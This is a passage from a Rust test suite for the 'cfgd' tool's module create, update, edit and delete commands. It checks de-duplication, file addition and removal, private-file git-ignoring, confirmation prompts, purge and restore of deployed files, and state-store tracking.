        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\n  description: Old desc\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleUpdateArgs {
        description: Some(String::new()),
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert_eq!(
        doc.metadata.description, None,
        "empty description should clear it"
    );
}

// ─── cmd_module_update_local — add duplicate depends is noop ────

#[test]
fn cmd_module_update_add_duplicate_depends_noop() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  depends:\n    - base\n",
    );

    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleUpdateArgs {
        depends: vec!["base".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert_eq!(doc.spec.depends.len(), 1, "should not duplicate depends");
}

// ─── cmd_module_update_local — add duplicate post-apply is noop ─

#[test]
fn cmd_module_update_add_duplicate_post_apply_noop() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  scripts:\n    postApply:\n      - echo hello\n",
    );

    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleUpdateArgs {
        post_apply: vec!["echo hello".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    let scripts = doc.spec.scripts.unwrap();
    assert_eq!(
        scripts.post_apply.len(),
        1,
        "should not duplicate post-apply script"
    );
}

// ─── cmd_module_update_local — add files ───────────────────────

#[test]
fn cmd_module_update_add_files() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );

    // Create a source file
    let source_file = dir.path().join("new-config.toml");
    std::fs::write(&source_file, "setting = true").unwrap();

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleUpdateArgs {
        files: vec![format!(
            "{}:~/.config/app/new-config.toml",
            source_file.display()
        )],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert_eq!(doc.spec.files.len(), 1, "should have one file");
    assert_eq!(doc.spec.files[0].source, "files/new-config.toml");

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Added file"),
        "should confirm file addition, got: {output}"
    );
}

// ─── cmd_module_update_local — remove files ────────────────────

#[test]
fn cmd_module_update_remove_files() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  files:\n    - source: files/config.toml\n      target: ~/.config/app/config.toml\n",
    );
    // Create the source file so it can be cleaned up
    std::fs::write(dir.path().join("modules/mod1/files/config.toml"), "content").unwrap();

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleUpdateArgs {
        files: vec!["-~/.config/app/config.toml".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert!(
        doc.spec.files.is_empty(),
        "files should be empty after removal"
    );

    // Verify the source file was cleaned up
    assert!(
        !dir.path().join("modules/mod1/files/config.toml").exists(),
        "source file should be deleted"
    );

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Removed file"),
        "should confirm file removal, got: {output}"
    );
}

// ─── cmd_module_update_local — remove nonexistent file warns ────

#[test]
fn cmd_module_update_remove_nonexistent_file_warns() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleUpdateArgs {
        files: vec!["-~/.nonexistent/file".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("not found in module"),
        "should warn about nonexistent file, got: {output}"
    );
}

// ─── cmd_module_update_local — add file with private flag ───────

#[test]
fn cmd_module_update_add_file_private() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );

    let source_file = dir.path().join("secret.key");
    std::fs::write(&source_file, "secret-data").unwrap();

    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleUpdateArgs {
        files: vec![format!("{}:~/.ssh/secret.key", source_file.display())],
        private: true,
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert!(doc.spec.files[0].private, "file should be marked private");

    let gitignore_path = dir.path().join(".gitignore");
    assert!(gitignore_path.exists(), "gitignore should be created");
    let gitignore = std::fs::read_to_string(&gitignore_path).unwrap();
    assert!(
        gitignore.contains("modules/mod1/files/secret.key"),
        "gitignore should contain private file path"
    );
}

// ─── cmd_module_delete — with yes flag succeeds ────────────────

#[test]
fn cmd_module_delete_with_yes_succeeds() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "to-delete",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: to-delete\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "to-delete", true, false, false)
    })
    .unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Deleted"),
        "should confirm deletion, got: {output}"
    );
    assert!(
        !dir.path().join("modules/to-delete").exists(),
        "module directory should be removed"
    );
}

#[test]
fn cmd_module_delete_without_yes_and_prompt_confirmed_proceeds_with_deletion() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    // yes=false → the production code reaches `prompt_confirm(...)`. With
    // the new harness queuing Confirm(true), the prompt returns Ok(true)
    // and the deletion proceeds exactly as the yes=true case does.
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "prompt-yes-mod",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: prompt-yes-mod\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) = cfgd_core::output::Printer::for_test_with_prompt_responses_at(
        vec![cfgd_core::output::PromptAnswer::Confirm(true)],
        cfgd_core::output::Verbosity::Normal,
    );

    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "prompt-yes-mod", false, false, false)
    })
    .unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Deleted"),
        "should confirm deletion, got: {output}"
    );
    assert!(
        !dir.path().join("modules/prompt-yes-mod").exists(),
        "module dir must be removed once prompt is confirmed"
    );
}

#[test]
#[cfg(unix)]
#[serial_test::serial]
fn cmd_module_edit_with_invalid_yaml_and_prompt_declined_breaks_with_warning() {
    // Drive the editor-validate loop's prompt-decline branch at
    // crud.rs:584-586. EDITOR=/bin/true is a no-op editor — it spawns,
    // exits 0, and leaves the file unchanged. The pre-existing module
    // yaml is intentionally invalid so parse_module Errs, the prompt
    // fires, the queue's Confirm(false) is returned, and the loop
    // breaks with the "Saved with validation errors" warning.
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "edit-broken",
        "this is not valid YAML for a Module document",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) = cfgd_core::output::Printer::for_test_doc_with_prompt_responses(vec![
        cfgd_core::output::PromptAnswer::Confirm(false),
    ]);

    let _editor = cfgd_core::test_helpers::EnvVarGuard::set("EDITOR", "/usr/bin/true");
    cmd_module_edit(&cli, &printer, "edit-broken")
        .expect("edit must return Ok even on Save-with-errors");
    drop(printer);

    let output = buf.human();
    assert!(
        output.contains("Saved with validation errors"),
        "should warn about invalid save: {output}"
    );
}

#[test]
#[serial_test::serial]
fn cmd_module_create_with_apply_and_yes_drives_full_apply_sequence() {
    // Drives the `if args.apply { ... }` block at the end of
    // cmd_module_create. With args.apply=true and args.yes=true the prompt is
    // bypassed and the reconciler.plan + run-skeleton path runs. An empty-spec
    // module has no packages/files so the plan ends up empty: the run renders
    // its header and the shared nothing-to-do verdict, and no heading of its
    // own.
    let dir = setup_config_dir();
    let _home = cfgd_core::with_test_home_guard(dir.path());
    let cli = test_cli(dir.path());
    std::fs::write(
        dir.path().join("cfgd.yaml"),
        "apiVersion: cfgd.io/v1alpha1\nkind: Config\nmetadata:\n  name: t\nspec:\n  profile: default\n",
    )
    .unwrap();

    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let mut args = make_module_create_args("apply-noop-mod");
    args.apply = true;
    args.yes = true;
    args.description = Some("noop".to_string());

    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args))
        .expect("create-with-apply-yes (empty spec) should succeed");
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Created at"),
        "should announce create: {output}"
    );
    assert!(
        !output.contains("Modules"),
        "the invocation named the module it created, so the delta-only header \
         adds no Modules row for a module that pulled in no dependency: {output}"
    );
    assert!(
        output.contains(cfgd_core::reconciler::MSG_NOTHING_TO_DO),
        "an empty plan closes on the shared verdict: {output}"
    );
    assert!(
        !output.contains("Applying"),
        "the run header replaced the old 'Applying Module' heading: {output}"
    );
}

/// `cfgd module create --apply` sweeps the module cache only when its config
/// owns this machine's state store, as `cfgd apply` does. A `--config` outside
/// the default config directory with no `--state-dir` does not list what the
/// machine's own config reads, so a stale registry clone and a pinned tree
/// another config's lock names both stay; with `--state-dir` the same run
/// removes them.
#[test]
#[serial_test::serial]
fn module_create_apply_sweeps_the_module_cache_only_for_a_config_that_owns_the_store() {
    for owns in [false, true] {
        let dir = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(dir.path());
        let cli = super::Cli {
            state_dir: owns.then(|| dir.path().join("state")),
            cache_dir: Some(dir.path().join("cache")),
            ..test_cli(dir.path())
        };
        std::fs::write(
            dir.path().join("cfgd.yaml"),
            "apiVersion: cfgd.io/v1alpha1\nkind: Config\nmetadata:\n  name: t\nspec:\n  profile: default\n",
        )
        .unwrap();
        let root = cfgd_core::module_cache_root(cli.cache_dir.as_deref(), cli.scope()).unwrap();
        let (registry_clone, pinned_tree) =
            cfgd_core::test_helpers::plant_unread_module_trees(&root);

        let (printer, _buf) =
            cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
        let mut args = make_module_create_args("sweep-gate-mod");
        args.apply = true;
        args.yes = true;
        args.description = Some("noop".to_string());
        crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args))
            .expect("an empty module applies with nothing to do");
        assert_eq!(
            registry_clone.exists(),
            !owns,
            "owns the store: {owns}; the stale registry clone"
        );
        assert_eq!(
            pinned_tree.exists(),
            !owns,
            "owns the store: {owns}; the pinned tree nothing here reads"
        );
    }
}

/// `cfgd module create --apply` leaves alone the rows its scope never resolved.
///
/// The run resolves no profile at all: its desired set is the module the
/// command line named plus whatever that module depends on, so both halves of
/// the removal claim are ones it cannot make. Left at the builder's `true`
/// default it retired every `env-var` and `alias` row on the machine, which is
/// what `cfgd source remove` reads to find what a subscription put there, and
/// it resolved the standing findings of the entries it never checked.
///
/// Two runs, because the second half only shows on a converged env surface: the
/// first creates the module whose entries the file then holds, and the second
/// depends on it, so its plan carries a package install and no env write at
/// all, which is the state the trailing resolve arm answers in.
#[test]
#[serial_test::serial]
fn module_create_apply_keeps_the_rows_its_scope_never_resolved() {
    let _session = cfgd_core::test_helpers::SessionManagerShims::install();
    let _pm_guard =
        crate::cli::registry::PackageManagerFactoryGuard::hermetic_native_quoting_versions();
    let dir = setup_config_dir();
    let _home = cfgd_core::with_test_home_guard(dir.path());
    let cli = super::Cli {
        state_dir: Some(dir.path().join("state")),
        ..test_cli(dir.path())
    };
    std::fs::write(
        dir.path().join("cfgd.yaml"),
        "apiVersion: cfgd.io/v1alpha1\nkind: Config\nmetadata:\n  name: t\nspec:\n  profile: default\n",
    )
    .unwrap();

    let create = |args: &super::ModuleCreateArgs| {
        let (printer, _buf) =
            cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
        crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, args))
            .expect("create-with-apply must succeed");
    };

    // The module whose entries the env surface then holds.
    let mut base = make_module_create_args("scoped-base-mod");
    base.apply = true;
    base.yes = true;
    base.description = Some("base".to_string());
    base.env = vec!["QP6_SCOPED_VAR=1".to_string()];
    base.aliases = vec!["qp6scoped=echo scoped".to_string()];
    base.packages = vec!["qp6-base-tool".to_string()];
    create(&base);

    // Another layer's entries, recorded and standing, plus a finding for each
    // entry the second run DOES declare: the run converges neither.
    let foreign = [
        (
            cfgd_core::reconciler::ENV_VAR_RESOURCE_TYPE,
            "QP6_ACME_HOME",
        ),
        (cfgd_core::reconciler::ALIAS_RESOURCE_TYPE, "qp6acmeup"),
    ];
    let declared = [
        (
            cfgd_core::reconciler::ENV_VAR_RESOURCE_TYPE,
            "QP6_SCOPED_VAR",
        ),
        (cfgd_core::reconciler::ALIAS_RESOURCE_TYPE, "qp6scoped"),
    ];
    {
        let state = crate::cli::open_state_store(cli.state_dir.as_deref(), cli.scope())
            .expect("open state");
        // The first run WROTE the env surface, so its own entries were recorded
        // by the converging half no scope gates. Clearing them is what makes
        // the question asked of the second run "does it record these off a
        // surface it never touched", which is the half the flag gates.
        for (rtype, _) in declared {
            state
                .prune_managed_resources_except(rtype, &[])
                .expect("clear the rows the converging run recorded");
        }
        for (rtype, id) in foreign {
            state
                .upsert_managed_resource(
                    rtype,
                    id,
                    cfgd_core::reconciler::recorded_resource_kind(rtype, id),
                    None,
                    "acme",
                    None,
                    None,
                )
                .expect("seed tracking row");
        }
        for (rtype, id) in foreign.iter().chain(declared.iter()) {
            state
                .record_drift(
                    rtype,
                    id,
                    Some("declared"),
                    Some("missing or changed"),
                    "acme",
                )
                .expect("seed drift row");
        }
    }

    // The scoped run: it depends on the base module, so the base module's
    // entries are in its declared set and the env surface is already converged.
    let mut scoped = make_module_create_args("scoped-create-mod");
    scoped.apply = true;
    scoped.yes = true;
    scoped.description = Some("scoped".to_string());
    scoped.depends = vec!["scoped-base-mod".to_string()];
    scoped.packages = vec!["qp6-scoped-tool".to_string()];
    create(&scoped);

    let state =
        crate::cli::open_state_store(cli.state_dir.as_deref(), cli.scope()).expect("reopen state");
    let tracked: Vec<(String, String)> = state
        .managed_resources_by_source("acme")
        .expect("read tracking rows")
        .into_iter()
        .map(|r| (r.resource_type, r.resource_id))
        .collect();
    let all_tracked: Vec<(String, String)> = state
        .managed_resources()
        .expect("read every tracking row")
        .into_iter()
        .map(|r| (r.resource_type, r.resource_id))
        .collect();
    let standing: Vec<(String, String)> = state
        .unresolved_drift()
        .expect("read drift rows")
        .into_iter()
        .map(|e| (e.resource_type, e.resource_id))
        .collect();
    for (rtype, id) in foreign {
        assert!(
            tracked.contains(&(rtype.to_string(), id.to_string())),
            "a module-scoped apply retired the tracking row of an entry it never \
             resolved: {tracked:?}"
        );
    }
    for (rtype, id) in foreign.iter().chain(declared.iter()) {
        assert!(
            standing.contains(&(rtype.to_string(), (*id).to_string())),
            "a module-scoped apply resolved the finding of an entry it never \
             checked: {standing:?}"
        );
    }
    // The other side of the same switch: the flag gates RECORDING as well as
    // retiring, so a scoped run that converged nothing writes no tracking row
    // even for the entries it declared. Those get their rows from the next
    // whole-picture apply, the way `cfgd apply --module` leaves them. A
    // widening of the guard that recorded here would pass both assertions
    // above unnoticed.
    for (rtype, id) in declared {
        assert!(
            !all_tracked.contains(&(rtype.to_string(), id.to_string())),
            "a module-scoped apply recorded a tracking row for an entry it saw \
             only part of the picture for: {all_tracked:?}"
        );
    }
}

#[test]
#[serial_test::serial]
fn cmd_module_create_apply_prices_the_package_it_installs() {
    // `--apply` plans, so it renders AND PERSISTS `<mgr> install <pkg> (ver)`:
    // the same description reaches the apply journal and folds into the
    // module's packages_hash. A path that plans over unpriced modules writes a
    // hash over empty versions, and the next `cfgd apply` overwrites it with a
    // different one for an unchanged module. No snapshot binary covers this
    // command, which is how it was missed.
    let _pm_guard =
        crate::cli::registry::PackageManagerFactoryGuard::hermetic_native_quoting_versions();
    let dir = setup_config_dir();
    let _home = cfgd_core::with_test_home_guard(dir.path());
    let cli = test_cli(dir.path());
    std::fs::write(
        dir.path().join("cfgd.yaml"),
        "apiVersion: cfgd.io/v1alpha1\nkind: Config\nmetadata:\n  name: t\nspec:\n  profile: default\n",
    )
    .unwrap();

    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let mut args = make_module_create_args("priced-create-mod");
    args.apply = true;
    args.yes = true;
    // A package name no other test shares: the version memo is keyed by
    // (manager, package) for the whole process.
    args.packages = vec!["qp4-created-tool".to_string()];

    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args))
        .expect("create-with-apply must succeed");
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains(&format!("({})", crate::cli::registry::FAKE_NATIVE_VERSION)),
        "the install action must carry the version its manager quoted: {output}"
    );
}

#[test]
fn cmd_module_create_interactive_drives_full_prompt_sequence_via_harness() {
    // Interactive mode at crud.rs:43-83 was uncovered for many sessions
    // because Printer::for_test()'s prompt_text returned Err. The new
    // PromptAnswer::Text queue drives all 6 prompts:
    //   1. Description
    //   2. Dependencies (comma-separated)
    //   3. Package loop iter 1 (non-empty → push)
    //   4. Package loop iter 2 (empty → break)
    //   5. File loop iter 1 (empty → break immediately)
    //   6. Post-apply script loop iter 1 (empty → break immediately)
    // is_interactive at lines 33-41 fires iff every content flag is empty;
    // make_module_create_args() already returns that shape.
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let (printer, buf) = cfgd_core::output::Printer::for_test_with_prompt_responses_at(
        vec![
            cfgd_core::output::PromptAnswer::Text("Interactive build module".to_string()),
            cfgd_core::output::PromptAnswer::Text("nodejs,git".to_string()),
            cfgd_core::output::PromptAnswer::Text("ripgrep".to_string()),
            cfgd_core::output::PromptAnswer::Text("".to_string()),
            cfgd_core::output::PromptAnswer::Text("".to_string()),
            cfgd_core::output::PromptAnswer::Text("".to_string()),
        ],
        cfgd_core::output::Verbosity::Normal,
    );
    let args = make_module_create_args("interactive-mod");

    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args))
        .expect("interactive create should succeed");
    drop(printer);

    // The module yaml should be written with the prompted fields.
    let yaml_path = dir
        .path()
        .join("modules")
        .join("interactive-mod")
        .join("module.yaml");
    assert!(yaml_path.exists(), "module.yaml must be created");
    let yaml = std::fs::read_to_string(&yaml_path).unwrap();
    assert!(
        yaml.contains("Interactive build module"),
        "prompted description must persist: {yaml}"
    );
    assert!(
        yaml.contains("nodejs") && yaml.contains("git"),
        "prompted deps must persist: {yaml}"
    );
    assert!(
        yaml.contains("ripgrep"),
        "prompted package must persist: {yaml}"
    );
    // The "Add file" / "Add post-apply" loops were exited on empty input —
    // no files or scripts should appear in the doc.
    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Created at"),
        "should announce create: {output}"
    );
}

#[test]
fn cmd_module_delete_without_yes_and_prompt_declined_returns_cancelled() {
    // yes=false + prompt=Confirm(false) takes the early-return arm at
    // crud.rs:626-627 — prints "Cancelled" and leaves the module dir
    // on disk.
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "prompt-no-mod",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: prompt-no-mod\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) = cfgd_core::output::Printer::for_test_with_prompt_responses_at(
        vec![cfgd_core::output::PromptAnswer::Confirm(false)],
        cfgd_core::output::Verbosity::Normal,
    );

    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "prompt-no-mod", false, false, false)
    })
    .unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Cancelled"),
        "should print Cancelled after no, got: {output}"
    );
    assert!(
        dir.path().join("modules/prompt-no-mod").exists(),
        "module dir must remain when prompt is declined"
    );
}

// ─── cmd_module_delete — refused when profiles reference module ─

#[test]
fn cmd_module_delete_refused_when_profile_references() {
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "referenced",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: referenced\nspec:\n  packages: []\n",
    );

    // Add the module to the profile
    let profile_path = dir.path().join("profiles/default.yaml");
    std::fs::write(
            &profile_path,
            "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: default\nspec:\n  modules:\n    - referenced\n",
        ).unwrap();

    let cli = test_cli(dir.path());
    let printer = make_printer();

    let err = crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "referenced", true, false, false)
    })
    .unwrap_err();
    assert!(
        err.to_string().contains("referenced by profile"),
        "should refuse deletion when profiles reference module, got: {err}"
    );
}

// ─── cmd_module_delete — with purge removes target files ────────

#[test]
fn cmd_module_delete_with_purge() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    let dir = setup_config_dir();
    let target_dir = tempfile::tempdir().unwrap();
    let target_file = target_dir.path().join("deployed.conf");
    std::fs::write(&target_file, "deployed content").unwrap();

    let yaml = format!(
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: purge-mod\nspec:\n  files:\n    - source: files/config\n      target: {}\n",
        cfgd_core::to_posix_string(&target_file)
    );
    make_module(dir.path(), "purge-mod", &yaml);

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "purge-mod", true, true, false)
    })
    .unwrap();

    assert!(!target_file.exists(), "target file should be purged");
    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Purged"),
        "should report purge, got: {output}"
    );
}

#[test]
fn a_module_whose_files_cannot_be_read_is_not_deleted() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    let dir = setup_config_dir();
    make_module(dir.path(), "broken", "kind: Module\nspec: [\n");
    let module_dir = dir.path().join("modules/broken");
    let deployed = test_home.path().join("deployed.conf");
    std::fs::write(&deployed, "deployed content").unwrap();
    let cli = test_cli(dir.path());
    let recorded = cfgd_core::to_posix_string(&deployed);
    let state = open_state_store(cli.state_dir.as_deref(), cli.scope()).unwrap();
    let apply = state
        .record_apply(
            "default",
            "plan",
            cfgd_core::state::ApplyStatus::Success,
            None,
        )
        .unwrap();
    state
        .upsert_module_file("broken", &recorded, "hash", "Copy", apply)
        .unwrap();
    drop(state);

    for (purge, undone) in [(true, "purged"), (false, "restored")] {
        let (printer, _buf) =
            cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
        let err = crate::cli::RunContext::for_test(&cli, &printer, |run| {
            cmd_module_delete(run, "broken", true, purge, false)
        })
        .unwrap_err();
        let meta = err
            .downcast_ref::<crate::cli::CliErrorMeta>()
            .expect("a refusal carries its payload");
        assert_eq!(meta.error_kind, "module_unreadable");
        let message = err.to_string();
        assert!(
            message.contains(&format!("none of its files were {undone}")),
            "{message}"
        );
        assert!(message.contains("module.yaml"), "the cause: {message}");
        assert!(message.contains("~/deployed.conf"), "{message}");
        assert_eq!(meta.extras["deployedFiles"], serde_json::json!([recorded]));
        assert_eq!(meta.extras["purge"], purge);
        assert!(module_dir.join("module.yaml").exists());
        assert!(deployed.exists());
    }

    // With no document either, the recorded files still stop the delete.
    std::fs::remove_file(module_dir.join("module.yaml")).unwrap();
    let (printer, _buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "broken", true, true, false)
    })
    .unwrap_err();
    assert!(module_dir.exists());

    let empty = dir.path().join("modules/empty");
    std::fs::create_dir_all(&empty).unwrap();
    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "empty", true, true, false)
    })
    .unwrap();
    assert!(!empty.exists());
}

// ─── cmd_module_delete — without purge restores symlinks ────────

#[test]
fn cmd_module_delete_restores_symlinked_files() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    let dir = setup_config_dir();
    let target_dir = tempfile::tempdir().unwrap();
    let target_file = target_dir.path().join("restored.conf");
    let module_source = dir.path().join("modules/restore-mod/files/config");
    std::fs::create_dir_all(module_source.parent().unwrap()).unwrap();
    std::fs::write(&module_source, "original content").unwrap();

    // Create symlink from target to module source
    #[cfg(unix)]
    std::os::unix::fs::symlink(&module_source, &target_file).unwrap();
    #[cfg(windows)]
    std::os::windows::fs::symlink_file(&module_source, &target_file).unwrap();

    let yaml = format!(
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: restore-mod\nspec:\n  files:\n    - source: files/config\n      target: {}\n",
        cfgd_core::to_posix_string(&target_file)
    );
    // Write module.yaml (module dir already created above)
    std::fs::write(dir.path().join("modules/restore-mod/module.yaml"), &yaml).unwrap();

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "restore-mod", true, false, false)
    })
    .unwrap();

    assert!(
        target_file.exists(),
        "target file should still exist after restore"
    );
    assert!(
        !target_file.is_symlink(),
        "target should be a regular file, not a symlink"
    );
    let contents = std::fs::read_to_string(&target_file).unwrap();
    assert_eq!(contents, "original content", "content should be restored");

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Restored"),
        "should report restoration, got: {output}"
    );
}

// ─── cmd_module_delete — purge mode with a directory target ─────

#[test]
fn cmd_module_delete_with_purge_removes_directory_target() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    // The `cmd_module_delete_with_purge` test covers the file branch of
    // the purge loop (`fs::remove_file`). This test covers the directory
    // branch (`fs::remove_dir_all`) — a module whose deployed target is
    // a real directory, not a file. Without this, the dir-purge arm
    // would silently rot if a refactor mis-typed the recursion.
    let dir = setup_config_dir();
    let target_root = tempfile::tempdir().unwrap();
    let target_dir = target_root.path().join("deployed-dir");
    std::fs::create_dir_all(target_dir.join("inner")).unwrap();
    std::fs::write(target_dir.join("inner/data.conf"), "deployed").unwrap();

    let yaml = format!(
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: purge-dir-mod\nspec:\n  files:\n    - source: files/config\n      target: {}\n",
        cfgd_core::to_posix_string(&target_dir)
    );
    make_module(dir.path(), "purge-dir-mod", &yaml);

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "purge-dir-mod", true, true, false)
    })
    .unwrap();

    assert!(
        !target_dir.exists(),
        "purge mode must recursively remove a directory target"
    );
    let captured = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        captured.contains("Purged") && captured.contains("deployed-dir"),
        "purge log line must name the removed directory: {captured}"
    );
}

// ─── cmd_module_delete — default mode restores from a dir source ─

#[test]
#[cfg(unix)]
fn cmd_module_delete_default_mode_restores_directory_source_via_copy_dir() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    // The `cmd_module_delete_restores_symlinked_files` test covers the
    // file-source branch of the restore loop (`fs::copy`). This test
    // covers the directory-source branch (`copy_dir_recursive`) — when
    // the module's `files/<source>` is a directory whose contents must
    // be replicated at the target.
    let dir = setup_config_dir();
    let target_root = tempfile::tempdir().unwrap();
    let target = target_root.path().join("restored-dir");

    let module_source = dir.path().join("modules/restore-dir-mod/files/payload");
    std::fs::create_dir_all(&module_source).unwrap();
    std::fs::write(module_source.join("a.txt"), "alpha").unwrap();
    std::fs::write(module_source.join("b.txt"), "beta").unwrap();

